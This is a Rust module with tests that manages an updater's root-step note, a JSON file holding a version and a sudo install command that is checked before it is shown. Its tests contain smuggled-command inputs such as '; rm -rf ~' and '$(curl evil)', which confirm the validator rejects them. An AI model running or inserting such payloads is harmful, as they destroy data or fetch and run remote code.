//! ADR-0151 Amendment A (t-6046): the note `agora update` leaves when one step as administrator is left on a machine whose login
//! services run the root-owned copy of the program (the root step), and the node's reading of it for `NodeOnline.root_step_build` and
//! `root_step_command`.
//!
//! The note is `<home>/update/root-step.json`, owner-only and written atomically: `{ "build": "<the version installed>", "command":
//! "<the exact install line>" }`. A later update replaces it or removes it. The node reads it each time it says `NodeOnline`, and only
//! while it does not run that build does the step hold; once it runs it, the step was taken (and the restart done) and the node removes
//! the note. The command is never free text: it is kept only as [`agora_protocol::root_step_kept`] keeps it, and only when its second
//! path is the program the namespaces profile names (agent-224's review). A note that cannot be read or is not kept is logged and
//! ignored, never shown.

use std::io;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

pub mod install_state;
pub mod managed;
pub mod signed_release;
pub mod transaction;

/// Where the note is, under the program's home (`AGORA_HOME`).
pub const NOTE: &str = "update/root-step.json";

/// The note's path under `home`.
pub fn note_path(home: &Path) -> PathBuf {
    home.join(NOTE)
}

#[derive(serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
struct Note {
    build: String,
    command: String,
}

/// `agora update`'s side: leaves the note for `build` and `command` when they are kept (`Ok(true)`), else removes an earlier note
/// (`Ok(false)`), so a note never says more than the last update did.
pub fn write(home: &Path, build: &str, command: &str) -> io::Result<bool> {
    let path = note_path(home);
    let Some((build, command)) = agora_protocol::root_step_kept(build, command) else {
        remove(&path)?;
        return Ok(false);
    };
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let text = serde_json::to_vec(&Note { build, command })
        .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))?;
    agora_platform::write_private(&path, &text)?;
    Ok(true)
}

/// Removes the note at `path`; none there is not an error.
pub fn remove(path: &Path) -> io::Result<()> {
    match std::fs::remove_file(path) {
        Err(e) if e.kind() != io::ErrorKind::NotFound => Err(e),
        _ => Ok(()),
    }
}

/// Where a node reads its root step: the note, and the program the namespaces profile names (`None`: no profile, so no step holds).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Source {
    pub note: PathBuf,
    pub named: Option<PathBuf>,
}

static CONFIGURED: OnceLock<Source> = OnceLock::new();

/// The program's start says where this process's node reads its root step (once; a second call changes nothing).
pub fn configure(source: Source) {
    let _ = CONFIGURED.set(source);
}

/// What [`configure`] set, if anything.
pub fn configured() -> Option<&'static Source> {
    CONFIGURED.get()
}

impl Source {
    /// The step that holds for a node running `own_build`: `(build, command)` while the note names another build, kept, with its
    /// command installing over the profile's program. A note naming `own_build` is removed (the step was taken); a note that cannot
    /// be read, does not parse, or is not kept is logged and ignored.
    pub fn step(&self, own_build: &str) -> Option<(String, String)> {
        let max = u64::try_from(agora_protocol::MAX_ROOT_STEP_BYTES).unwrap_or(u64::MAX);
        let bytes = match agora_platform::read_small_regular_file_no_follow(&self.note, max) {
            Ok(b) => b,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return None,
            Err(e) => return ignored(&self.note, &format!("unreadable ({})", e.kind())),
        };
        let Ok(note) = serde_json::from_slice::<Note>(&bytes) else {
            return ignored(&self.note, "not a note");
        };
        let Some((build, command)) = agora_protocol::root_step_kept(&note.build, &note.command)
        else {
            return ignored(&self.note, "not kept");
        };
        let to = agora_protocol::root_step_paths(&command).map(|(_, to)| to);
        if to.is_none() || to != self.named.as_deref().and_then(Path::to_str) {
            return ignored(&self.note, "not the profile's program");
        }
        if build == own_build {
            match remove(&self.note) {
                Ok(()) => crate::log_line!("root-step: taken: {build}"),
                Err(e) => crate::log_line!("root-step: note not removed: {}", e.kind()),
            }
            return None;
        }
        Some((build, command))
    }
}

fn ignored(note: &Path, why: &str) -> Option<(String, String)> {
    crate::log_line!("root-step: note ignored: {why}: {}", note.display());
    None
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)] // unwrap is allowed in tests

    use super::*;

    const TO: &str = "/usr/libexec/agora-step/agora";
    const COMMAND: &str =
        "sudo install -o root -g root -m 0755 /home/eda/.local/bin/agora /usr/libexec/agora-step/agora";

    struct TempDir(PathBuf);

    impl TempDir {
        fn path(&self) -> &Path {
            &self.0
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// A scratch home of its own per test (tests run in parallel in one process).
    fn home() -> (TempDir, Source) {
        static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
        let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("agora-root-step-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let source = Source {
            note: note_path(&dir),
            named: Some(PathBuf::from(TO)),
        };
        (TempDir(dir), source)
    }

    #[test]
    fn an_update_leaves_the_note_owner_only_and_a_later_one_replaces_or_removes_it() {
        let (dir, source) = home();
        assert!(write(dir.path(), "0.3.66", COMMAND).unwrap());
        assert_eq!(
            source.step("0.3.65"),
            Some(("0.3.66".into(), COMMAND.into()))
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = std::fs::metadata(&source.note)
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o077, 0, "owner-only, not {mode:o}");
        }
        assert!(write(dir.path(), "0.3.67", COMMAND).unwrap());
        assert_eq!(
            source.step("0.3.65"),
            Some(("0.3.67".into(), COMMAND.into()))
        );
        // A step that is not kept is never written, and takes the earlier note away.
        assert!(!write(dir.path(), "0.3.68", &format!("{COMMAND}; rm -rf ~")).unwrap());
        assert!(!source.note.exists());
        assert_eq!(source.step("0.3.65"), None);
        // Removing what is not there is not an error.
        assert!(!write(dir.path(), "", "").unwrap());
    }

    #[test]
    fn the_node_that_runs_the_build_removes_the_note() {
        let (dir, source) = home();
        write(dir.path(), "0.3.66", COMMAND).unwrap();
        assert_eq!(source.step("0.3.66"), None);
        assert!(!source.note.exists(), "the step was taken");
        assert_eq!(source.step("0.3.66"), None);
    }

    /// agent-224's review: what a person would paste into a root shell is never what the note says unless it is the one install over
    /// the profile's program. Nothing else is shown, and the note stays (only the node that runs its build removes it).
    #[test]
    fn a_note_that_is_not_the_one_install_over_the_profiles_program_is_never_shown() {
        let (dir, source) = home();
        let put = |text: &str| {
            std::fs::create_dir_all(source.note.parent().unwrap()).unwrap();
            std::fs::write(&source.note, text).unwrap();
        };
        let note = |build: &str, command: &str| {
            serde_json::to_string(&serde_json::json!({ "build": build, "command": command }))
                .unwrap()
        };
        for text in [
            note("0.3.66", &format!("{COMMAND}; rm -rf ~")),
            note("0.3.66", &format!("{COMMAND} $(curl evil)")),
            note("0.3.66", &format!("{COMMAND}\nrm -rf ~")),
            note(
                "0.3.66",
                "sudo install -o root -g root -m 0755 /home/eda/agora /tmp/agora",
            ),
            note("0.3.66\u{1b}[2J", COMMAND),
            note("", COMMAND),
            format!("{{\"build\":\"0.3.66\",\"command\":\"{COMMAND}\",\"run\":\"id\"}}"),
            "not json".to_string(),
            format!(
                "{{\"build\":\"0.3.66\",\"command\":\"{COMMAND}{}\"}}",
                " ".repeat(5000)
            ),
        ] {
            put(&text);
            assert_eq!(source.step("0.3.65"), None, "{text:?}");
            assert!(source.note.exists());
        }
        // Without a profile there is no root step, whatever the note says.
        put(&note("0.3.66", COMMAND));
        let none = Source {
            named: None,
            ..source.clone()
        };
        assert_eq!(none.step("0.3.65"), None);
        assert_eq!(
            source.step("0.3.65"),
            Some(("0.3.66".into(), COMMAND.into()))
        );
        drop(dir);
    }

    #[cfg(unix)]
    #[test]
    fn a_link_in_place_of_the_note_is_not_followed() {
        let (dir, source) = home();
        let real = dir.path().join("elsewhere.json");
        std::fs::write(
            &real,
            serde_json::json!({ "build": "0.3.66", "command": COMMAND }).to_string(),
        )
        .unwrap();
        std::fs::create_dir_all(source.note.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(&real, &source.note).unwrap();
        assert_eq!(source.step("0.3.65"), None);
    }
}
